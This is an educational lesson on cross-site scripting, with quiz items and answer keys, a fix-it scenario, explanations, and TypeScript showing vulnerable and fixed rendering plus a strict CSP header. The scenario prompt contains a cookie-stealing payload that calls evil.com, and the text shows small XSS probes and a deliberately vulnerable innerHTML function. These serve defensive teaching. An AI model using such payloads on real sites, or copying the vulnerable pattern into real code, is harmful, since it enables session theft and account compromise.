---
slug: xss
number: 79
title: XSS
track: security
summary: >-
  Cross-site scripting executes attacker-controlled script in another user's
  browser due to missing output encoding or sanitization.
prerequisites: []
related:
  - csrf
  - cors
  - waf
quiz:
  beginner:
    - question: What is Cross-Site Scripting (XSS)?
      options:
        - A browser blocking a cross-origin font file
        - An attacker running SQL commands on your PostgreSQL server
        - >-
          An attacker running arbitrary JavaScript inside a victim's browser in
          the context of your website's origin
        - A TLS certificate mismatch
      answer: 2
      explanation: >-
        XSS lets attacker-controlled script execute with the victim's browser
        permissions on your origin—reading DOM data, making authenticated API
        calls, or stealing non-HttpOnly tokens.
    - question: >-
        What is the primary defense against XSS when rendering untrusted text in
        HTML?
      options:
        - Storing HTML in Base64
        - Using `SameSite=Lax` cookies
        - Enabling HSTS
        - >-
          Context-aware output encoding (escaping `<`, `>`, `&`, quotes) so the
          browser renders text rather than executing markup
      answer: 3
      explanation: >-
        Modern template engines and frameworks (React JSX, Go `html/template`)
        auto-escape text in HTML body context, turning `<script>` into harmless
        literal text.
    - question: >-
        Why does `HttpOnly` on a session cookie help mitigate XSS impact, and
        why is it NOT a complete fix?
      options:
        - >-
          `HttpOnly` stops `document.cookie` from reading the cookie, but an XSS
          payload can still make authenticated `fetch()` calls on the victim's
          behalf
        - '`HttpOnly` prevents all JavaScript from running on the page'
        - '`HttpOnly` encrypts HTML templates'
        - '`HttpOnly` disables `innerHTML`'
      answer: 0
      explanation: >-
        With XSS, the attacker runs code inside the user's browser session—even
        without reading the cookie, they can invoke `/api/transfer` directly
        from the page.
  intermediate:
    - question: >-
        Why is HTML entity escaping alone insufficient when inserting untrusted
        data into an `<a href="...">` attribute?
      options:
        - HTML entities are ignored in `<a>` tags
        - >-
          An attacker can supply `javascript:alert(1)` which contains no `<` or
          `>` characters and executes when clicked
        - Browsers strip `href` attributes over HTTPS
        - CSP blocks all `<a>` tags
      answer: 1
      explanation: >-
        Output encoding must be *context-aware*: URL attributes require scheme
        validation (`https:` or `http:` only), rejecting `javascript:` and
        `data:`.
    - question: >-
        How does a strict Content Security Policy (CSP) with nonces act as
        defense-in-depth against XSS?
      options:
        - By automatically sanitizing SQL queries
        - By encrypting all cookies in localStorage
        - >-
          By disallowing `unsafe-inline` and `unsafe-eval`, browsers refuse to
          execute injected `<script>` tags that lack the server-generated
          per-response cryptographic nonce
        - By replacing TLS certificates
      answer: 2
      explanation: >-
        Even if an injection bug slips into HTML, a strict CSP (`script-src
        'nonce-...' 'strict-dynamic'`) prevents the browser from executing
        unauthorized inline or external scripts.
    - question: What is DOM-based XSS?
      options:
        - 'XSS caused by missing `Vary: Origin`'
        - XSS that only affects Internet Explorer
        - XSS stored inside a database backup
        - >-
          Client-side JavaScript reads untrusted data (e.g., `location.search`
          or `location.hash`) and writes it to a dangerous sink like
          `element.innerHTML` without sanitization
      answer: 3
      explanation: >-
        DOM XSS happens entirely in the browser when client code passes
        untrusted sources into execution sinks (`innerHTML`, `eval`,
        `document.write`) instead of safe sinks (`textContent`).
scenario:
  prompt: >
    Your support portal lets users set a display name and personal website link,
    and includes a client-side search page. A security researcher demonstrates
    two XSS bugs:

    1. A profile website set to
    `javascript:fetch('https://evil.com?c='+document.cookie)` executes when an
    admin clicks the user's name.

    2. The search page renders `resultsEl.innerHTML = "Results for: " + query`
    from `location.search`.

    Fix both vulnerabilities and add a Content Security Policy (CSP) header as
    defense-in-depth.
  hints:
    - >-
      Address URL scheme validation for `href`, safe DOM sinks (`textContent`)
      instead of `innerHTML`, and strict CSP.
    - Remember why `unsafe-inline` defeats CSP.
  answer: >
    1. **Fix URL attribute injection:** Parse the profile URL with `new
    URL(rawUrl)` and allow **only** `http:` and `https:` protocols (rejecting
    `javascript:`, `data:`, `vbscript:`), in addition to HTML-escaping attribute
    values.

    2. **Fix DOM XSS:** Replace `resultsEl.innerHTML = ...` with
    `resultsEl.textContent = "Results for: " + query` (or safe DOM node
    construction via `document.createTextNode`). Never pass untrusted input into
    `innerHTML` or `dangerouslySetInnerHTML` without a strict HTML sanitizer
    like DOMPurify.

    3. **Add `HttpOnly` to session cookies:** Ensure session cookies cannot be
    read via `document.cookie`.

    4. **Deploy strict CSP:** Send `Content-Security-Policy: default-src 'self';
    script-src 'nonce-<random>' 'strict-dynamic'; object-src 'none'; base-uri
    'self'` (no `unsafe-inline` or `unsafe-eval`).
---

## Beginner

**Cross-Site Scripting (XSS)** occurs when an application includes untrusted user input in a web page without proper encoding or sanitization, tricking the victim's browser into executing attacker-supplied JavaScript as if it came from your trusted site.

XSS comes in three common forms: **Stored** (saved in a database, like a comment), **Reflected** (echoed from a URL query parameter), and **DOM-based** (client-side JS writes untrusted data into `innerHTML`).

**Analogy:** Imagine a bulletin board where anyone can post a note. Normally people read the text as a message. XSS is when someone writes a note disguised as an official PA announcement, and the building intercom reads it aloud as an order to everyone in the room.

```mermaid
flowchart TD
  Source["Untrusted Input (Query / DB / Form)"] --> Safe{"Context-aware encoding / safe sink?"}
  Safe -- "No: innerHTML or raw template" --> Exec["Browser executes attacker JS on your origin"]
  Safe -- "Yes: textContent / escaped + CSP" --> Text["Browser renders harmless literal text"]
```

### When XSS risk is highest
- **Rendering user-supplied HTML or Markdown:** Rich-text editors, comments, and user profiles.
- **Dynamic URLs and client-side DOM manipulation:** `href` attributes, `innerHTML`, `dangerouslySetInnerHTML`, and `eval()`.

### When you are protected
- **Auto-escaping templates + safe DOM APIs:** Using React JSX (`{value}`), `textContent`, strict URL scheme checks, and a `nonce`-based CSP.

## Intermediate

Preventing XSS requires **context-aware output encoding** (HTML body, attribute, JavaScript, and URL contexts each have different rules), **HTML sanitization** when rich markup is genuinely needed, and **CSP** as a second line of defense.

### Trade-offs and failure modes
- **Encoding vs. Sanitization:** Encoding turns `<b>hi</b>` into literal text (`&lt;b&gt;hi&lt;/b&gt;`), which is safest for plain text. If you must render user-authored rich HTML, run it through an actively maintained allowlist sanitizer (e.g., DOMPurify) that strips `<script>`, `onload=`, and `javascript:` URLs.
- **`href` / `src` URL context:** Standard HTML escaping (`&lt;`, `&quot;`) does *not* stop `javascript:alert(1)` inside `<a href="...">`. Always validate that the parsed URL protocol is `http:` or `https:`.
- **Weak CSP (`unsafe-inline`):** Adding `'unsafe-inline'` to `script-src` to make legacy inline scripts work completely neutralizes CSP against XSS. Use per-request cryptographic nonces (`'nonce-...'`) instead.
- **JSON-in-HTML pitfalls:** Embedding JSON inside `<script>window.__DATA__ = ...</script>` can break out if the JSON contains `</script>`. Escape `<` as `\u003c` when serializing JSON into HTML.

### Tunable knobs

| Control | Recommended setting | Purpose |
| --- | --- | --- |
| DOM text sink | `textContent` / `createTextNode` | Never parses input as HTML |
| Rich-HTML sanitizer | Strict allowlist (e.g., DOMPurify) | Strips scripts and event handlers |
| URL `href` allowlist | `https:` and `http:` only | Blocks `javascript:` and `data:` execution |
| CSP `script-src` | `'nonce-<128-bit>' 'strict-dynamic'` | Blocks injected inline/external scripts |

### Common mistakes
- **Using `innerHTML` for plain text:** Always use `textContent`.
- **Blacklisting `<script>` with regex:** Attackers immediately use `<img src=x onerror=alert(1)>` or `<svg onload=...>`.
- **Forgetting `object-src 'none'` and `base-uri 'self'` in CSP:** Leaves plugin and relative-URL hijacking paths open.

## Worked Example

Vulnerable DOM + URL handling next to context-aware safe code and a strict CSP header:

```typescript
// VULNERABLE: Raw innerHTML and unvalidated href allow script execution
function renderProfileVulnerable(container: HTMLElement, name: string, website: string) {
  container.innerHTML = `<a href="${website}">${name}</a>`;
}

// FIXED: Safe URL protocol check + safe DOM APIs (no HTML string building)
function safeHttpUrl(raw: string): string {
  try {
    const parsed = new URL(raw);
    if (parsed.protocol === "https:" || parsed.protocol === "http:") {
      return parsed.toString();
    }
  } catch {
    // Invalid URL falls through to safe default
  }
  return "#";
}

function renderProfileSafe(container: HTMLElement, name: string, website: string) {
  const link = document.createElement("a");
  link.href = safeHttpUrl(website);
  link.rel = "noopener noreferrer";
  link.textContent = name; // Safe sink: never executes HTML/JS
  container.replaceChildren(link);
}
```

Pair with a strict per-response Content Security Policy header:

```http
Content-Security-Policy: default-src 'self'; script-src 'nonce-r4nd0mN0nc3' 'strict-dynamic'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```
